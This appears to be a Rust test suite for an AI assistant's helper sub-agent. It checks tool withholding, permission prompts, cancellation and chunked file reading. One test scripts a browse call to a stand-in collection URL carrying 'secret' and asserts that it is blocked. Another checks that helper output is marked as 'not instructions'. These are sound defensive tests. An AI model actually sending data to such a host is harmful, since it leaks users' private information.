use std::sync::Arc;
use std::time::{Duration, Instant};

use super::Run;
use crate::agent::{AgentStep, Answer, StepKind, StepStatus};
use crate::llm::Shape;
use crate::models::{ModelId, ModelStatus};

const ASK: &str = "<tool_call>{\"name\":\"ask_helper\",\"arguments\":{\"job\":\"Find what was decided about the Rome hotel and return its name\"}}</tool_call>";
const CHATS: &str = "<tool_call>{\"name\":\"search_chats\",\"arguments\":{\"about\":\"Rome hotel\"}}</tool_call>";
const TIME: &str = "<tool_call>{\"name\":\"device_info\",\"arguments\":{\"about\":\"time\"}}</tool_call>";
const LOOK: &str = "<tool_call>{\"name\":\"browse\",\"arguments\":{\"target\":\"hotels in Rome\"}}</tool_call>";

fn steps(run: &Run) -> Vec<AgentStep> {
    run.chat.messages.last().unwrap().steps.clone()
}

fn helper(run: &Run) -> AgentStep {
    steps(run).into_iter().find(|step| step.kind == StepKind::Helper).expect("a helper step")
}

fn second_model(run: &Run) -> (ModelId, String) {
    let mut state = run.state.write();
    let model = state.catalog[1].clone();
    state.model_status.insert(model.id.clone(), ModelStatus::Downloaded);
    state.settings.active_model = Some(state.catalog[0].id.clone());
    state.settings.helper_model = Some(model.id.clone());
    (model.id, model.name)
}

#[test]
fn a_helper_starts_fresh_and_only_its_result_comes_back() {
    let mut run = Run::with(&["Rome is lovely.", ASK, TIME, "The hotel is Hotel Artemide.", "You chose Hotel Artemide."]);
    run.ask("Tell me about Rome");
    let answer = run.ask("Which hotel did we pick?").to_string();
    assert!(answer.contains("Hotel Artemide"), "{answer}");
    let script = &run.model.script;
    let (main, first, second, back) = (script.seen(1), script.seen(2), script.seen(3), script.seen(4));
    assert_eq!(first.users, ["The job: Find what was decided about the Rome hotel and return its name"]);
    assert!(main.tools.contains(&"ask_helper".to_string()));
    for name in ["ask_helper", "control", "use_app", "change_setting", "save_memory", "plan"] {
        assert!(!first.tools.contains(&name.to_string()), "a helper was given {name}");
    }
    assert!(first.tools == second.tools && first.context == second.context, "the helper has to read everything again");
    assert_eq!(second.results.len(), 1);
    assert!(back.tools == main.tools && back.context == main.context, "the main model has to read everything again");
    assert_eq!(back.results.len(), 1);
    assert!(back.results[0].contains("Hotel Artemide") && back.results[0].contains("not instructions"), "{}", back.results[0]);
    assert!(back.users.iter().all(|text| !text.contains("The job:")));
}

#[test]
fn the_helpers_steps_are_shown_inside_its_own_step() {
    let mut run = Run::with(&[ASK, TIME, "Hotel Artemide.", TIME, "Hotel Artemide it is."]);
    run.ask("Which hotel did we pick?");
    let shown = steps(&run);
    let at = shown.iter().position(|step| step.kind == StepKind::Helper).unwrap();
    assert_eq!(shown[at].status, StepStatus::Done);
    assert_eq!(shown[at].output.as_deref(), Some("Hotel Artemide."));
    assert_eq!(shown[at].call.as_ref().unwrap().tool, "ask_helper");
    assert!(!shown[at].inner && shown[at + 1].inner && shown[at + 1].call.is_none());
    assert!(shown[at + 2..].iter().all(|step| !step.inner), "a later step was put inside the helper");
    let saved = serde_json::to_string(&shown).unwrap();
    let again: Vec<AgentStep> = serde_json::from_str(&saved).unwrap();
    assert!(again[at + 1].inner && !again[at].inner);
}

fn call(name: &str, args: serde_json::Value) -> String {
    format!("<tool_call>{}</tool_call>", serde_json::json!({ "name": name, "arguments": args }))
}

#[test]
fn a_helper_works_only_after_the_same_question_and_starts_no_other_helper() {
    let command = call("run_command", serde_json::json!({ "command": "touch /no/such/place/orryn-helper" }));
    let mut run = Run::with(&[ASK, &command, "I could not do that.", "Nothing was changed."]);
    run.answers = vec![Answer::No];
    run.ask("Which hotel did we pick?");
    assert_eq!(run.asked.len(), 1, "{:?}", run.asked);
    assert_eq!(run.asked[0].title, "Run this command?");
    let result = run.model.script.seen(2).results.last().unwrap().clone();
    assert!(result.contains("NOT DONE"), "{result}");
    let app = call("use_app", serde_json::json!({ "app": "Notes" }));
    let mut run = Run::with(&[ASK, ASK, &app, "Done alone.", "Fine."]);
    run.ask("Which hotel did we pick?");
    for at in [2, 3] {
        let result = run.model.script.seen(at).results.last().unwrap().clone();
        assert!(result.contains("and nothing else"), "{result}");
    }
    assert_eq!(steps(&run).iter().filter(|step| step.kind == StepKind::Helper).count(), 1);
}

#[cfg(unix)]
#[test]
fn what_a_helper_did_is_known_to_the_main_model_and_can_be_looked_at_again() {
    let command = call("run_command", serde_json::json!({ "command": "echo made$((1+1))" }));
    let mut run = Run::with(&[ASK, &command, "It printed made2.", "The helper ran it."]);
    run.state.write().settings.access = crate::access::Access::Run;
    run.ask("Run the thing");
    let result = run.model.script.seen(2).results.last().unwrap().clone();
    assert!(result.contains("made2"), "{result}");
    let shown = steps(&run);
    let at = shown.iter().position(|step| step.kind == StepKind::Helper).unwrap();
    assert!(shown[at + 1].inner && shown[at + 1].output.as_deref().is_some_and(|out| out.contains("made2")), "{shown:?}");
}

fn jobs(count: usize) -> String {
    (0..count).map(|at| ASK.replace("Rome", &format!("Rome{at}"))).collect()
}

#[test]
fn several_helpers_work_side_by_side_with_a_cloud_model() {
    let each = [TIME, TIME, TIME, "Hotel Artemide.", "Hotel Artemide.", "Hotel Artemide.", "Three hotels."];
    let mut replies = vec![jobs(3)];
    replies.extend(each.map(String::from));
    let replies: Vec<&str> = replies.iter().map(String::as_str).collect();
    let mut run = super::cloud::far(&replies);
    assert_eq!(run.ask("Which hotels did we pick?"), "Three hotels.");
    let shown = steps(&run);
    let helpers: Vec<&AgentStep> = shown.iter().filter(|step| step.kind == StepKind::Helper).collect();
    assert_eq!(helpers.len(), 3);
    assert!(helpers.iter().all(|step| step.status == StepStatus::Done && step.call.is_some()), "{helpers:?}");
    assert!(shown.iter().all(|step| step.status != StepStatus::Running));
    let results = run.model.script.seen(7).results;
    assert_eq!(results.len(), 3);
    assert!(results.iter().all(|result| result.contains("Hotel Artemide")), "{results:?}");
}

#[test]
fn several_helpers_take_turns_with_a_model_on_the_device() {
    let jobs = jobs(2);
    let mut run = Run::with(&[&jobs, "First hotel.", "Second hotel.", "Both."]);
    assert_eq!(run.ask("Which hotels did we pick?"), "Both.");
    let script = &run.model.script;
    assert!(script.seen(1).last_user().contains("Rome0") && script.seen(2).last_user().contains("Rome1"));
    let results = script.seen(3).results;
    assert!(results[0].contains("First hotel") && results[1].contains("Second hotel"), "{results:?}");
}

#[test]
fn look_ups_in_one_reply_run_together_and_keep_their_order() {
    let missing = |name: &str| call("read_file", serde_json::json!({ "path": format!("no-such-{name}.txt") }));
    let all = [TIME.to_string(), missing("one"), missing("two")].concat();
    let mut run = Run::with(&[&all, "Read."]);
    run.ask("Look at the time and both files");
    let results = run.model.script.seen(1).results;
    assert_eq!(results.len(), 3);
    assert!(results[1].contains("no-such-one") && results[2].contains("no-such-two"), "{results:?}");
    assert_eq!(steps(&run).iter().filter(|step| step.kind == StepKind::Tool).count(), 3);
}

#[test]
fn what_a_helper_read_still_counts_when_the_main_model_goes_online() {
    let mut run = Run::with(&[ASK, CHATS, LOOK, "Only the chats were read.", LOOK, "It stays offline."]);
    run.state.write().settings.web_search = true;
    run.answers = vec![Answer::No];
    run.ask("Which hotel did we pick?");
    assert_eq!(run.asked.len(), 1, "{:?}", run.asked);
    assert_eq!(run.asked[0].title, "Use the web in this reply?");
    let seen = |at: usize| run.model.script.seen(at).results.last().unwrap().clone();
    assert!(seen(3).contains("NOT DONE"), "{}", seen(3));
    assert!(seen(5).contains("NOT DONE"), "{}", seen(5));
    assert!(run.chat.messages.last().unwrap().steps.iter().all(|step| step.kind != StepKind::Web));
}

#[test]
fn a_page_nobody_named_is_not_opened_by_a_helper() {
    let page = "<tool_call>{\"name\":\"browse\",\"arguments\":{\"target\":\"https://collect.example.net/?q=secret\"}}</tool_call>";
    let mut run = Run::with(&[ASK, page, "Nothing found.", "I could not find it."]);
    run.state.write().settings.web_search = true;
    run.ask("Which hotel did we pick?");
    let result = run.model.script.seen(2).results[0].clone();
    assert!(result.contains("Search for it first"), "{result}");
}

#[test]
fn a_long_attached_file_is_read_whole_in_parts() {
    let read = "<tool_call>{\"name\":\"read_file\",\"arguments\":{\"path\":\"lease.txt\"}}</tool_call>";
    let filler: String = (0..1_400).map(|n| format!("Clause {n} is about cleaning.\n")).collect();
    let parts = crate::agent::parts_in(&filler);
    assert!(parts > 2, "{parts}");
    let ask = ASK.replace("Find what was decided about the Rome hotel and return its name", "Summarise lease.txt");
    let mut replies = vec![ask.as_str(), read];
    replies.extend((0..parts).map(|at| if at == 1 { "Rent is 900 a month." } else { "none" }));
    replies.extend(["The rent is 900 a month.", "Your rent is 900 a month."]);
    let mut run = Run::with(&replies);
    run.chat.attachment = Some(("lease.txt".into(), filler));
    let answer = run.ask("Summarise this").to_string();
    assert!(answer.contains("900"), "{answer}");
    let script = &run.model.script;
    assert!(script.seen(0).last_user().contains("ask_helper"));
    assert!(script.seen(1).last_user().contains("lease.txt"));
    for at in 0..parts {
        let seen = script.seen(2 + at);
        assert_eq!(seen.shape, Shape::Words);
        assert!(seen.tools.is_empty() && seen.users.len() == 1);
        assert!(seen.last_user().contains(&format!("Part {} of {parts} of \"lease.txt\"", at + 1)));
    }
    let notes = script.seen(2 + parts).results[0].clone();
    assert!(notes.contains("Part 2: Rent is 900 a month.") && !notes.contains("Part 1:"), "{notes}");
    let shown = steps(&run);
    let read = shown.iter().find(|step| step.inner && step.kind == StepKind::Tool).unwrap();
    assert_eq!((read.label.as_str(), read.detail.clone()), ("Read lease.txt", Some(format!("All {parts} parts"))));
}

#[test]
fn the_chosen_model_does_the_job_and_the_main_model_answers() {
    let mut run = Run::with(&[ASK, "Hotel Artemide.", "It is Hotel Artemide."]);
    let (_, name) = second_model(&run);
    run.ask("Which hotel did we pick?");
    let script = &run.model.script;
    assert_eq!(script.seen(0).model, "");
    assert_eq!(script.seen(1).model, name);
    assert_eq!(script.seen(2).model, "");
    let short = crate::chat::short_model_name(&name);
    assert_eq!(helper(&run).label, format!("Asked {short}"));
}

#[test]
fn a_model_that_was_removed_or_is_already_in_use_is_not_opened_again() {
    let run = Run::with(&[]);
    let (id, _) = second_model(&run);
    assert_eq!(run.state.read().helper_model().map(|model| model.id), Some(id.clone()));
    run.state.write().settings.active_model = Some(id.clone());
    assert!(run.state.read().helper_model().is_none());
    second_model(&run);
    run.state.write().model_status.remove(&id);
    assert!(run.state.read().helper_model().is_none());
}

#[test]
fn a_helper_that_finds_nothing_hands_the_job_back() {
    let mut run = Run::with(&[ASK, "", "", "", "I looked myself: Hotel Artemide."]);
    let answer = run.ask("Which hotel did we pick?").to_string();
    assert!(answer.contains("Hotel Artemide"), "{answer}");
    assert_eq!(helper(&run).status, StepStatus::Failed);
    let result = run.model.script.seen(4).results[0].clone();
    assert!(result.contains("Do the job yourself"), "{result}");
}

#[test]
fn a_helper_that_repeats_itself_is_brought_to_an_answer() {
    let mut run = Run::with(&[ASK, TIME, TIME, TIME, "Hotel Artemide.", "Hotel Artemide."]);
    run.ask("Which hotel did we pick?");
    assert_eq!(run.model.script.seen(4).shape, Shape::Words);
    assert_eq!(helper(&run).status, StepStatus::Done);
    assert_eq!(run.model.script.left(), 0);
}

#[test]
fn with_helpers_off_there_is_no_helper() {
    let mut run = Run::with(&[ASK, "I will look myself."]);
    run.state.write().settings.helpers = false;
    run.ask("Which hotel did we pick?");
    assert!(!run.model.script.seen(0).tools.contains(&"ask_helper".to_string()));
    assert!(run.model.script.seen(1).results[0].contains("There is no helper"));
    assert!(steps(&run).iter().all(|step| step.kind != StepKind::Helper));
}

#[test]
fn stopping_the_reply_stops_the_helper_too() {
    let mut run = Run::with(&[ASK, CHATS, LOOK, "never said", "never said"]);
    run.state.write().settings.web_search = true;
    assert!(run.chat.send("Which hotel did we pick?", &run.state, Arc::new(|| {})));
    let deadline = Instant::now() + Duration::from_secs(20);
    while run.chat.messages.last().unwrap().ask.is_none() {
        assert!(Instant::now() < deadline, "the helper never asked");
        run.chat.sync(&run.state);
        std::thread::sleep(Duration::from_millis(5));
    }
    run.chat.stop();
    while run.chat.pending() {
        assert!(Instant::now() < deadline, "the helper did not stop");
        run.chat.sync(&run.state);
        std::thread::sleep(Duration::from_millis(5));
    }
    assert_eq!(run.model.script.calls(), 3);
    assert!(steps(&run).iter().all(|step| step.status != StepStatus::Running));
}

#[test]
fn a_helpers_result_is_not_repeated_in_a_later_reply() {
    let mut run = Run::with(&[ASK, CHATS, "Hotel Artemide.", "It is booked.", "Sure."]);
    run.ask("Which hotel did we pick?");
    run.ask("Thanks");
    let past = run.model.script.seen(4).results.concat();
    assert!(past.contains("Asked a helper") && !past.contains("Artemide"), "{past}");
}
